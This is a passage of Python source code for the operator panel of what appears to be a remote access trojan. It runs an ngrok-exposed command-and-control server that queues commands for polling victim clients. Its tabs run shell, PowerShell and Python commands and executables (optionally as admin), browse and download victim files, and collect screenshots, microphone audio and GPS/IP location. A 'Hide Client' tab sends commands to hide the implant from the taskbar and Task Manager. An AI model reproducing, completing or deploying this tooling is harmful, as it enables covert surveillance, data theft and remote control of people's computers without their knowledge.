                                      bg='#4CAF50', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.chat_send_btn.pack(side=tk.LEFT, padx=5)
        
        self.chat_refresh_btn = tk.Button(chat_input_frame, text="🔄 Refresh", command=self.refresh_chat,
                                        bg='#2196F3', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.chat_refresh_btn.pack(side=tk.LEFT, padx=5)
        
        self.chat_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                     width=90, height=5,
                                                     bg='#0a0a0a', fg='#00ff00', 
                                                     font=('Consolas', 9))
        self.chat_output.pack(pady=5, fill=tk.X, padx=10)
    
    def setup_logs_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📋 Client Logs (Live)")
        
        self.client_log_display = scrolledtext.ScrolledText(tab, wrap=tk.WORD,
                                                            width=90, height=25,
                                                            bg='#0a0a0a', fg='#00ff00', 
                                                            font=('Consolas', 9))
        self.client_log_display.pack(pady=5, padx=10, fill=tk.BOTH, expand=True)
        self.client_log_display.config(state=tk.DISABLED)
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=5, fill=tk.X, padx=10)
        
        self.refresh_logs_btn = tk.Button(btn_frame, text="🔄 Refresh Logs", command=self.refresh_client_logs,
                                         bg='#2196F3', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.refresh_logs_btn.pack(side=tk.LEFT, padx=5)
        
        self.clear_logs_btn = tk.Button(btn_frame, text="🗑 Clear", command=self.clear_client_logs,
                                       bg='#FF9800', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.clear_logs_btn.pack(side=tk.LEFT, padx=5)
    
    def setup_xshare_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📂 XSHARE Files")
        
        admin_frame = tk.LabelFrame(tab, text=f"📁 Admin XSHARE: {XSHARE_FOLDER}", 
                                   font=('Arial', 9, 'bold'),
                                   fg='#4CAF50', bg='#0a0a0a')
        admin_frame.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        
        admin_list_frame = tk.Frame(admin_frame, bg='#0a0a0a')
        admin_list_frame.pack(pady=5, padx=10, fill=tk.BOTH, expand=True)
        
        admin_scroll = tk.Scrollbar(admin_list_frame)
        admin_scroll.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.admin_file_list = tk.Listbox(admin_list_frame, bg='#1a1a1a', fg='#00ff00', 
                                          font=('Consolas', 9), yscrollcommand=admin_scroll.set)
        self.admin_file_list.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        admin_scroll.config(command=self.admin_file_list.yview)
        self.admin_file_list.bind('<Double-Button-1>', self.admin_open_file)
        
        admin_btn_frame = tk.Frame(admin_frame, bg='#0a0a0a')
        admin_btn_frame.pack(pady=5, padx=10, fill=tk.X)
        
        self.refresh_admin_files_btn = tk.Button(admin_btn_frame, text="🔄 Refresh Admin Files", 
                                                command=self.refresh_admin_files,
                                                bg='#2196F3', fg='black', padx=10,
                                                font=('Arial', 8, 'bold'))
        self.refresh_admin_files_btn.pack(side=tk.LEFT, padx=5)
        
        self.open_admin_folder_btn = tk.Button(admin_btn_frame, text="📂 Open Admin XSHARE", 
                                              command=self.open_admin_xshare,
                                              bg='#FF9800', fg='black', padx=10,
                                              font=('Arial', 8, 'bold'))
        self.open_admin_folder_btn.pack(side=tk.LEFT, padx=5)
        
        client_frame = tk.LabelFrame(tab, text="📁 Client XSHARE (Desktop)", 
                                    font=('Arial', 9, 'bold'),
                                    fg='#FF9800', bg='#0a0a0a')
        client_frame.pack(pady=5, fill=tk.BOTH, expand=True, padx=10)
        
        client_list_frame = tk.Frame(client_frame, bg='#0a0a0a')
        client_list_frame.pack(pady=5, padx=10, fill=tk.BOTH, expand=True)
        
        client_scroll = tk.Scrollbar(client_list_frame)
        client_scroll.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.client_file_list2 = tk.Listbox(client_list_frame, bg='#1a1a1a', fg='#00ff00', 
                                          font=('Consolas', 9), yscrollcommand=client_scroll.set)
        self.client_file_list2.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        client_scroll.config(command=self.client_file_list2.yview)
        self.client_file_list2.bind('<Double-Button-1>', self.client_open_file)
        
        client_btn_frame = tk.Frame(client_frame, bg='#0a0a0a')
        client_btn_frame.pack(pady=5, padx=10, fill=tk.X)
        
        self.refresh_client_files_btn = tk.Button(client_btn_frame, text="🔄 Refresh Client Files", 
                                                 command=self.refresh_client_files,
                                                 bg='#2196F3', fg='black', padx=10,
                                                 font=('Arial', 8, 'bold'))
        self.refresh_client_files_btn.pack(side=tk.LEFT, padx=5)
        
        self.download_client_file_btn = tk.Button(client_btn_frame, text="⬇ Download Selected", 
                                                 command=self.download_selected_client_file,
                                                 bg='#4CAF50', fg='black', padx=10,
                                                 font=('Arial', 8, 'bold'))
        self.download_client_file_btn.pack(side=tk.LEFT, padx=5)
    
    def setup_gps_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📍 GPS & IP Info")
        
        info_frame = tk.Frame(tab, bg='#0a0a0a')
        info_frame.pack(pady=20, padx=20, fill=tk.BOTH, expand=True)
        
        self.gps_output = scrolledtext.ScrolledText(info_frame, wrap=tk.WORD,
                                                    width=90, height=20,
                                                    bg='#0a0a0a', fg='#00ff00', 
                                                    font=('Consolas', 9))
        self.gps_output.pack(pady=10, padx=10, fill=tk.BOTH, expand=True)
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=10, fill=tk.X, padx=20)
        
        self.get_gps_btn = tk.Button(btn_frame, text="📍 Get Client GPS & IP", command=self.get_client_gps,
                                    bg='#4CAF50', fg='black', padx=20, pady=10,
                                    font=('Arial', 10, 'bold'))
        self.get_gps_btn.pack(pady=5)
        
        self.gps_status = tk.Label(tab, text="Click button to fetch client location", 
                                   fg='#888', bg='#0a0a0a')
        self.gps_status.pack(pady=5)
    
    def setup_apps_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="📦 Apps & Programs")
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=10, fill=tk.X, padx=10)
        
        self.refresh_apps_btn = tk.Button(btn_frame, text="🔄 Refresh Apps", command=self.refresh_apps,
                                         bg='#2196F3', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.refresh_apps_btn.pack(side=tk.LEFT, padx=5)
        
        self.run_app_btn = tk.Button(btn_frame, text="▶ Run Selected", command=self.run_selected_app,
                                    bg='#4CAF50', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.run_app_btn.pack(side=tk.LEFT, padx=5)
        
        self.app_args_entry = tk.Entry(btn_frame, width=30, bg='#1a1a1a', fg='#00ff00')
        self.app_args_entry.pack(side=tk.LEFT, padx=5)
        self.app_args_entry.insert(0, "Arguments (optional)")
        
        tk.Label(btn_frame, text="Search:", fg='white', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        self.app_search_entry = tk.Entry(btn_frame, width=20, bg='#1a1a1a', fg='#00ff00')
        self.app_search_entry.pack(side=tk.LEFT, padx=5)
        self.app_search_entry.bind('<KeyRelease>', self.search_apps)
        
        app_frame = tk.Frame(tab, bg='#0a0a0a')
        app_frame.pack(pady=5, padx=10, fill=tk.BOTH, expand=True)
        
        app_scroll = tk.Scrollbar(app_frame)
        app_scroll.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.apps_list = tk.Listbox(app_frame, bg='#1a1a1a', fg='#00ff00', 
                                   font=('Consolas', 9), yscrollcommand=app_scroll.set)
        self.apps_list.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        app_scroll.config(command=self.apps_list.yview)
        self.apps_list.bind('<Double-Button-1>', lambda e: self.run_selected_app())
        
        self.apps_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                    width=90, height=5,
                                                    bg='#0a0a0a', fg='#00ff00', 
                                                    font=('Consolas', 9))
        self.apps_output.pack(pady=5, fill=tk.X, padx=10)
    
    def setup_search_exe_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="🔍 Search EXE")
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=10, fill=tk.X, padx=10)
        
        tk.Label(btn_frame, text="Search:", fg='white', bg='#0a0a0a').pack(side=tk.LEFT, padx=5)
        
        self.search_exe_entry = tk.Entry(btn_frame, width=40, bg='#1a1a1a', fg='#00ff00')
        self.search_exe_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        self.search_exe_entry.bind('<KeyRelease>', self.search_exe_files)
        
        self.search_exe_btn = tk.Button(btn_frame, text="🔍 Search", command=self.search_exe_files,
                                      bg='#2196F3', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.search_exe_btn.pack(side=tk.LEFT, padx=5)
        
        self.run_exe_btn = tk.Button(btn_frame, text="▶ Run Selected", command=self.run_selected_exe,
                                    bg='#4CAF50', fg='black', padx=15, font=('Arial', 9, 'bold'))
        self.run_exe_btn.pack(side=tk.LEFT, padx=5)
        
        self.run_exe_args_entry = tk.Entry(btn_frame, width=20, bg='#1a1a1a', fg='#00ff00')
        self.run_exe_args_entry.pack(side=tk.LEFT, padx=5)
        self.run_exe_args_entry.insert(0, "Args")
        
        self.run_as_admin_var = tk.IntVar()
        tk.Checkbutton(btn_frame, text="Run as Admin", variable=self.run_as_admin_var,
                      fg='white', bg='#0a0a0a', selectcolor='#0a0a0a').pack(side=tk.LEFT, padx=5)
        
        exe_frame = tk.Frame(tab, bg='#0a0a0a')
        exe_frame.pack(pady=5, padx=10, fill=tk.BOTH, expand=True)
        
        exe_scroll = tk.Scrollbar(exe_frame)
        exe_scroll.pack(side=tk.RIGHT, fill=tk.Y)
        
        self.exe_list = tk.Listbox(exe_frame, bg='#1a1a1a', fg='#00ff00', 
                                  font=('Consolas', 9), yscrollcommand=exe_scroll.set)
        self.exe_list.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        exe_scroll.config(command=self.exe_list.yview)
        
        self.exe_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                   width=90, height=5,
                                                   bg='#0a0a0a', fg='#00ff00', 
                                                   font=('Consolas', 9))
        self.exe_output.pack(pady=5, fill=tk.X, padx=10)
    
    def setup_hide_tab(self):
        tab = tk.Frame(self.notebook, bg='#0a0a0a')
        self.notebook.add(tab, text="🕵️ Hide Client")
        
        btn_frame = tk.Frame(tab, bg='#0a0a0a')
        btn_frame.pack(pady=30, padx=20, fill=tk.X)
        
        tk.Label(btn_frame, text="🕵️ Client Stealth Options", font=('Arial', 14, 'bold'), 
                fg='#FF9800', bg='#0a0a0a').pack(pady=10)
        
        self.hide_taskbar_btn = tk.Button(btn_frame, text="🙈 Hide from Taskbar", 
                                         command=self.hide_taskbar,
                                         bg='#f44336', fg='white', padx=30, pady=15,
                                         font=('Arial', 12, 'bold'))
        self.hide_taskbar_btn.pack(pady=10)
        
        self.hide_taskmgr_btn = tk.Button(btn_frame, text="🕵️ Hide from Task Manager", 
                                         command=self.hide_taskmanager,
                                         bg='#FF9800', fg='black', padx=30, pady=15,
                                         font=('Arial', 12, 'bold'))
        self.hide_taskmgr_btn.pack(pady=10)
        
        self.show_all_btn = tk.Button(btn_frame, text="👁️ Show All", 
                                     command=self.show_all,
                                     bg='#4CAF50', fg='black', padx=30, pady=15,
                                     font=('Arial', 12, 'bold'))
        self.show_all_btn.pack(pady=10)
        
        self.hide_output = scrolledtext.ScrolledText(tab, wrap=tk.WORD, 
                                                    width=90, height=10,
                                                    bg='#0a0a0a', fg='#00ff00', 
                                                    font=('Consolas', 9))
        self.hide_output.pack(pady=10, fill=tk.BOTH, expand=True, padx=20)
    
    def hide_taskbar(self):
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log("🙈 Hiding client from taskbar...", 'output')
        if self.httpd:
            self.httpd.pending_command = f"HIDE_TASKBAR|{self.current_client}"
        self.log("✅ Command sent to hide from taskbar!", 'output')
    
    def hide_taskmanager(self):
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log("🕵️ Hiding client from Task Manager...", 'output')
        if self.httpd:
            self.httpd.pending_command = f"HIDE_TASKMGR|{self.current_client}"
        self.log("✅ Command sent to hide from Task Manager!", 'output')
    
    def show_all(self):
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        self.log("👁️ Showing client...", 'output')
        if self.httpd:
            self.httpd.pending_command = f"SHOW_ALL|{self.current_client}"
        self.log("✅ Command sent to show client!", 'output')
    
    def log(self, message, area='output'):
        timestamp = datetime.now().strftime("%H:%M:%S")
        targets = {
            'output': self.output_area,
            'ps': self.ps_output,
            'py': self.py_output,
            'dll': self.dll_output,
            'run': self.run_output,
            'transfer': self.transfer_output,
            'screenshot': self.screenshot_output,
            'camera': self.camera_output,
            'voice': self.voice_output,
            'chat': self.chat_output,
            'gps': self.gps_output,
            'apps': self.apps_output,
            'exe': self.exe_output,
            'hide': self.hide_output
        }
        target = targets.get(area, self.output_area)
        if target:
            target.insert(tk.END, f"[{timestamp}] {message}\n")
            target.see(tk.END)
    
    def log_transfer(self, message):
        self.log(message, 'transfer')
    
    def log_client(self, message):
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.client_logs.append(f"[{timestamp}] {message}")
        try:
            if hasattr(self, 'client_log_display'):
                self.client_log_display.config(state=tk.NORMAL)
                self.client_log_display.insert(tk.END, f"[{timestamp}] {message}\n")
                self.client_log_display.see(tk.END)
                self.client_log_display.config(state=tk.DISABLED)
        except:
            pass
    
    def refresh_clients(self):
        self.log("🔄 Refreshing client list...")
        clients_list = list(self.clients.keys())
        if clients_list:
            self.client_combo['values'] = clients_list
            if not self.current_client or self.current_client not in clients_list:
                self.client_combo.set(clients_list[0])
                self.current_client = clients_list[0]
                self.client_info_label.config(text=f"✅ Controlling: {self.current_client}")
            self.log(f"✅ Found {len(clients_list)} clients")
        else:
            self.client_combo.set("No Clients")
            self.client_combo['values'] = ["No Clients"]
            self.current_client = None
            self.client_info_label.config(text="")
    
    # ========== REFRESH FUNCTIONS ==========
    
    def refresh_console(self):
        self.log("🔄 Console refreshed", 'output')
        if self.httpd and self.current_client:
            self.httpd.pending_command = f"REFRESH_CONSOLE|{self.current_client}"
    
    def refresh_ps(self):
        self.log("🔄 PowerShell refreshed", 'ps')
        if self.httpd and self.current_client:
            self.httpd.pending_command = f"REFRESH_PS|{self.current_client}"
    
    def refresh_py(self):
        self.log("🔄 Python refreshed", 'py')
        if self.httpd and self.current_client:
            self.httpd.pending_command = f"REFRESH_PY|{self.current_client}"
    
    def refresh_browse_list(self):
        if self.client_connected and self.httpd and self.current_client:
            path = self.download_path_entry.get().strip()
            if not path:
                path = "C:\\"
            self.log_transfer(f"📂 Refreshing: {path}")
            self.httpd.pending_command = f"BROWSE {path}|{self.current_client}"
    
    def refresh_screenshot(self):
        self.capture_screenshot()
    
    def refresh_apps(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        self.log("📦 Refreshing installed apps...", 'apps')
        if self.httpd and self.current_client:
            self.httpd.pending_command = f"APPS|{self.current_client}"
    
    def refresh_chat(self):
        self.log("💬 Chat refreshed", 'chat')
        if self.httpd:
            self.httpd.pending_command = f"REFRESH_CHAT|{self.current_client}"
    
    def search_apps(self, event=None):
        search_text = self.app_search_entry.get().strip().lower()
        self.apps_list.delete(0, tk.END)
        for app in self.all_apps:
            if search_text in app.lower():
                self.apps_list.insert(tk.END, app)
    
    def search_exe_files(self, event=None):
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        search_text = self.search_exe_entry.get().strip()
        if not search_text:
            self.exe_list.delete(0, tk.END)
            return
        self.log(f"🔍 Searching for: {search_text} on {self.current_client}", 'exe')
        if self.httpd:
            self.httpd.pending_command = f"SEARCH_EXE {search_text}|{self.current_client}"
    
    def run_selected_exe(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        selection = self.exe_list.curselection()
        if not selection:
            messagebox.showerror("Error", "Select an EXE first!")
            return
        
        exe_path = self.exe_list.get(selection[0])
        args = self.run_exe_args_entry.get().strip()
        if args == "Args":
            args = ""
        run_as_admin = self.run_as_admin_var.get() == 1
        
        self.log(f"▶ Running: {exe_path} {args} on {self.current_client}", 'exe')
        cmd = f"RUN_EXE_PATH {exe_path}|{args}|{run_as_admin}|{self.current_client}"
        if self.httpd:
            self.httpd.pending_command = cmd
    
    def run_selected_app(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        selection = self.apps_list.curselection()
        if not selection:
            messagebox.showerror("Error", "Select an app first!")
            return
        
        app_name = self.apps_list.get(selection[0])
        args = self.app_args_entry.get().strip()
        if args == "Arguments (optional)":
            args = ""
        
        self.log(f"▶ Running: {app_name} {args} on {self.current_client}", 'apps')
        if self.httpd:
            self.httpd.pending_command = f"RUN_APP {app_name}|{args}|{self.current_client}"
    
    # ========== XSHARE TAB FUNCTIONS ==========
    
    def refresh_admin_files(self):
        try:
            self.admin_file_list.delete(0, tk.END)
            for f in os.listdir(XSHARE_FOLDER):
                if os.path.isfile(os.path.join(XSHARE_FOLDER, f)):
                    file_path = os.path.join(XSHARE_FOLDER, f)
                    size = os.path.getsize(file_path)
                    mtime = datetime.fromtimestamp(os.path.getmtime(file_path)).strftime("%Y-%m-%d %H:%M:%S")
                    size_str = format_size(size)
                    self.admin_file_list.insert(tk.END, f"{f} | {size_str} | {mtime}")
        except:
            pass
    
    def open_admin_xshare(self):
        try:
            os.startfile(XSHARE_FOLDER)
        except:
            pass
    
    def admin_open_file(self, event):
        selection = self.admin_file_list.curselection()
        if selection:
            item = self.admin_file_list.get(selection[0])
            filename = item.split(' | ')[0]
            try:
                os.startfile(os.path.join(XSHARE_FOLDER, filename))
            except:
                pass
    
    def refresh_client_files(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        if not self.current_client:
            self.log("⚠️ No client selected")
            return
        self.log(f"📂 Refreshing client {self.current_client} XSHARE files...")
        self.log_client(f"Admin requested client XSHARE files from {self.current_client}")
        if self.httpd:
            self.httpd.pending_command = f"LIST_XSHARE|{self.current_client}"
    
    def client_open_file(self, event):
        selection = self.client_file_list2.curselection()
        if selection:
            item = self.client_file_list2.get(selection[0])
            filename = item.split(' | ')[0]
            self.log(f"📂 Selected: {filename}")
            self.download_selected_client_file()
    
    def download_selected_client_file(self):
        if not self.client_connected:
            messagebox.showerror("Error", "No client connected!")
            return
        
        if not self.current_client:
            messagebox.showerror("Error", "Select a client first!")
            return
        
        selection = self.client_file_list2.curselection()
        if not selection:
            messagebox.showerror("Error", "Select a file first!")
            return
        
        item = self.client_file_list2.get(selection[0])
        filename = item.split(' | ')[0]
        self.log(f"⬇ Downloading: {filename} from {self.current_client}")
        self.log_client(f"Downloading from client {self.current_client}: {filename}")
        
        cmd = f"DOWNLOAD_XSHARE {filename}|{self.current_client}"
        if self.httpd:
            self.httpd.pending_command = cmd
    
    def open_xshare_folder(self):
        try:
            os.startfile(XSHARE_FOLDER)
        except:
            pass
    
    # ========== FUNCTIONS ==========
    
    def browse_dll(self):
        filename = filedialog.askopenfilename(filetypes=[("DLL", "*.dll"), ("All", "*.*")])
        if filename:
            self.dll_entry.delete(0, tk.END)
            self.dll_entry.insert(0, filename)
    
    def browse_run_file(self):
        filename = filedialog.askopenfilename(
            filetypes=[("Executable", "*.exe"), ("Python", "*.py"), ("All", "*.*")]
        )
        if filename:
            self.run_file_entry.delete(0, tk.END)
            self.run_file_entry.insert(0, filename)
    
    def browse_upload(self):
        filename = filedialog.askopenfilename()
        if filename:
            self.upload_entry.delete(0, tk.END)
            self.upload_entry.insert(0, filename)
    
    def copy_url(self):
        url = self.url_display.get()
        if url and url != "Start server to get URL":
            self.root.clipboard_clear()
            self.root.clipboard_append(url)
            self.log("📋 URL copied!")
            messagebox.showinfo("Success", "URL copied!")
        else:
            messagebox.showerror("Error", "Start server first!")
    
    def find_pid_from_target(self):
        target = self.target_entry.get().strip()
        if not target:
            messagebox.showerror("Error", "Enter a process name!")
            return
        
        try:
            for proc in psutil.process_iter(['pid', 'name']):
                try:
                    if proc.info['name'].lower() == target.lower() or target.lower() in proc.info['name'].lower():
                        self.pid_display.delete(0, tk.END)
                        self.pid_display.insert(0, str(proc.info['pid']))
                        self.log(f"🔍 Found {target} -> PID: {proc.info['pid']}", 'dll')
                        return
                except:
                    pass
            self.log(f"❌ Process not found: {target}", 'dll')
            messagebox.showerror("Error", f"Process not found: {target}")
        except Exception as e:
            self.log(f"❌ Error: {e}", 'dll')
    
    def get_pid_from_target(self, target):
        if target.isdigit():
            return int(target)
        
        try:
            for proc in psutil.process_iter(['pid', 'name']):
                try:
                    if proc.info['name'].lower() == target.lower() or target.lower() in proc.info['name'].lower():
                        return proc.info['pid']
                except:
                    pass
            return None
        except:
            return None
    
    def on_process_double_click(self, event):
        selection = self.process_tree.selection()
        if selection:
            pid = self.process_tree.item(selection[0])['values'][0]
            name = self.process_tree.item(selection[0])['values'][1]
            self.target_entry.delete(0, tk.END)
            self.target_entry.insert(0, name)
            self.pid_display.delete(0, tk.END)
            self.pid_display.insert(0, str(pid))
            self.log(f"🎯 Selected: {name} (PID: {pid})", 'dll')
    
    def start_server(self):
        try:
            port = int(self.port_entry.get())
            self.log(f"🚀 Starting server on port {port}...")
            
            self.server_thread = threading.Thread(target=self.run_http_server, args=(port,))
            self.server_thread.daemon = True
            self.server_thread.start()
            
            self.log("📡 Starting ngrok HTTP...")
            self.ngrok_process = subprocess.Popen(
                f'ngrok http {port}',
                shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            time.sleep(3)
            self.get_ngrok_url()
            
            self.server_running = True
            self.status_label.config(text="🟢 Online", fg='green')
            self.start_btn.config(state=tk.DISABLED)
            self.stop_btn.config(state=tk.NORMAL)
            
            self.log(f"✅ Server started!")
            self.log(f"🔗 URL: {self.base_url}")
            
        except Exception as e:
            self.log(f"❌ Error: {e}")
    
    def get_ngrok_url(self):
        try:
            response = requests.get('http://127.0.0.1:4040/api/tunnels', timeout=3)
            data = response.json()
            if data['tunnels']:
                self.base_url = data['tunnels'][0]['public_url']
                self.url_display.delete(0, tk.END)
                self.url_display.insert(0, self.base_url)
        except:
            pass
    
    def run_http_server(self, port):
        try:
            class Handler(http.server.SimpleHTTPRequestHandler):
                def do_GET(self):
                    parsed = urllib.parse.urlparse(self.path)
                    params = urllib.parse.parse_qs(parsed.query)
                    
                    if parsed.path == '/register':
                        client_name = params.get('name', ['Unknown'])[0]
                        self.server.client_connected = True
                        self.server.client_name = client_name
                        if client_name not in self.server.clients:
                            self.server.clients[client_name] = {"connected": True, "last_seen": datetime.now()}
                        self.send_response(200)
                        self.end_headers()
                        self.wfile.write(b'Registered')
                        return
                    
                    if parsed.path == '/poll':
                        cmd = self.server.pending_command if hasattr(self.server, 'pending_command') else ""
                        self.send_response(200)
                        self.end_headers()
                        self.wfile.write(cmd.encode())
                        self.server.pending_command = ""
                        return
                    
                    if parsed.path.startswith('/files/'):
                        filename = parsed.path.split('/')[-1]
                        file_dir = self.server.files_dir
                        file_path = os.path.join(file_dir, filename)
                        try:
                            with open(file_path, 'rb') as f:
                                content = f.read()
                            self.send_response(200)
                            self.send_header('Content-type', 'application/octet-stream')
                            self.send_header('Content-Disposition', f'attachment; filename={filename}')
                            self.end_headers()
                            self.wfile.write(content)
                        except:
                            self.send_response(404)
                            self.end_headers()
                        return
                    
                    if parsed.path == '/ping':
                        self.send_response(200)
                        self.end_headers()
                        self.wfile.write(b'pong')
                        return
                    
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(b'Admin Server Online')
                
                def do_POST(self):
                    if self.path == '/process_response':
                        try:
                            content_length = int(self.headers['Content-Length'])
                            post_data = self.rfile.read(content_length)
                            data = json.loads(post_data.decode())
                            self.server.process_data = data
                            
                            if isinstance(data, dict):
                                if data.get('type') == 'log':
                                    msg = data.get('msg', '')
                                    self.server.client_logs.append(f"[{datetime.now().strftime('%H:%M:%S')}] Client: {msg}")
                                    try:
                                        self.server.client_log_display.config(state=tk.NORMAL)
                                        self.server.client_log_display.insert(tk.END, f"[{datetime.now().strftime('%H:%M:%S')}] Client: {msg}\n")
                                        self.server.client_log_display.see(tk.END)
                                        self.server.client_log_display.config(state=tk.DISABLED)
                                    except:
                                        pass
                                elif data.get('type') == 'browse':
                                    try:
                                        self.server.client_file_list.delete(0, tk.END)
                                        for item in data.get('files', []):
                                            display = f"{'📁' if item['type'] == 'Folder' else '📄'} {item['name']}"
                                            if item['type'] == 'File':
                                                size = item.get('size', 0)
                                                display += f" | {format_size(size)}"
                                            self.server.client_file_list.insert(tk.END, display)
                                            self.server.browse_files = data.get('files', [])
                                    except:
                                        pass
                                elif data.get('type') == 'voice':
                                    try:
                                        voice_data = data.get('data', '')
                                        if voice_data:
                                            audio_bytes = base64.b64decode(voice_data)
                                            file_path = save_audio_wav(audio_bytes, "client_voice")
                                            self.server.voice_file_path = file_path
                                            self.server.log(f"🎤 Voice received: {os.path.basename(file_path)}", 'voice')
                                    except:
                                        pass
                                elif data.get('type') == 'screenshot':
                                    try:
                                        screenshot_data = data.get('data', '')
                                        filename = data.get('filename', f"screenshot_{int(time.time())}.png")
                                        if screenshot_data:
                                            img_bytes = base64.b64decode(screenshot_data)
                                            save_path = os.path.join(self.server.files_dir, filename)
                                            with open(save_path, 'wb') as f:
                                                f.write(img_bytes)
                                            self.server.log(f"📸 Screenshot saved: {filename}", 'screenshot')
                                            try:
                                                from PIL import Image
                                                import io
                                                img = Image.open(io.BytesIO(img_bytes))
                                                img.thumbnail((400, 300))
                                                photo = ImageTk.PhotoImage(img)
                                                self.server.screenshot_preview.config(image=photo)
                                                self.server.screenshot_preview.image = photo
                                            except:
                                                pass
                                    except:
                                        pass
                                elif data.get('type') == 'xshare_files':
                                    try:
                                        self.server.client_file_list2.delete(0, tk.END)
                                        for f in data.get('files', []):
                                            file_path = os.path.join(XSHARE_FOLDER, f)
                                            size = os.path.getsize(file_path) if os.path.exists(file_path) else 0
                                            mtime = datetime.fromtimestamp(os.path.getmtime(file_path)).strftime("%Y-%m-%d %H:%M:%S") if os.path.exists(file_path) else ""
                                            size_str = format_size(size)
                                            self.server.client_file_list2.insert(tk.END, f"{f} | {size_str} | {mtime}")
                                    except:
                                        pass
                                elif data.get('type') == 'xshare_download':
                                    try:
                                        filename = data.get('filename', '')
                                        file_data = data.get('data', '')
                                        if filename and file_data:
                                            save_path = os.path.join(self.server.files_dir, filename)
                                            with open(save_path, 'wb') as f:
                                                f.write(base64.b64decode(file_data))
                                            self.server.log(f"📁 XSHARE file saved: {filename}", 'transfer')
                                    except:
                                        pass
                                elif data.get('type') == 'cmd_result':
                                    try:
                                        result = data.get('result', '')
                                        cmd = data.get('cmd', '')
                                        self.server.client_logs.append(f"[{datetime.now().strftime('%H:%M:%S')}] CMD Result: {cmd}")
                                        # FULL OUTPUT - NO LIMITS
                                        try:
                                            if cmd.startswith("CMD"):
                                                self.server.output_area.insert(tk.END, f"{result}\n")
                                                self.server.output_area.see(tk.END)
                                            elif cmd.startswith("PS"):
                                                self.server.ps_output.insert(tk.END, f"{result}\n")
                                                self.server.ps_output.see(tk.END)
                                            elif cmd.startswith("PY"):
                                                self.server.py_output.insert(tk.END, f"{result}\n")
                                                self.server.py_output.see(tk.END)
                                        except:
                                            pass
                                    except:
                                        pass
                                elif data.get('type') == 'gps':
                                    try:
                                        gps_info = data.get('data', {})
                                        self.server.gps_output.delete(1.0, tk.END)
                                        self.server.gps_output.insert(tk.END, "📍 CLIENT GPS & IP INFORMATION\n")
                                        self.server.gps_output.insert(tk.END, "="*50 + "\n")
                                        self.server.gps_output.insert(tk.END, f"IP Address: {gps_info.get('ip', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, f"City: {gps_info.get('city', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, f"Region: {gps_info.get('region', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, f"Country: {gps_info.get('country', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, f"Latitude: {gps_info.get('lat', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, f"Longitude: {gps_info.get('lng', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, f"ISP: {gps_info.get('isp', 'Unknown')}\n")
                                        self.server.gps_output.insert(tk.END, "="*50 + "\n")
                                        self.server.gps_status.config(text="✅ GPS Info Received!")
                                    except:
                                        pass
                                elif data.get('type') == 'apps':
                                    try:
                                        apps = data.get('apps', [])
                                        self.server.all_apps = apps
                                        self.server.apps_list.delete(0, tk.END)
                                        for app in apps:
                                            self.server.apps_list.insert(tk.END, app)
                                        self.server.log(f"✅ Loaded {len(apps)} apps", 'apps')
                                    except:
                                        pass
                                elif data.get('type') == 'search_exe':
                                    try:
                                        results = data.get('results', [])
                                        self.server.exe_list.delete(0, tk.END)
                                        for exe in results:
                                            self.server.exe_list.insert(tk.END, exe)
                                        self.server.log(f"🔍 Found {len(results)} EXE files", 'exe')
                                    except:
                                        pass
                                elif data.get('type') == 'chat_response':
                                    try:
                                        msg = data.get('msg', '')
                                        if msg:
                                            self.server.chat_display.config(state=tk.NORMAL)
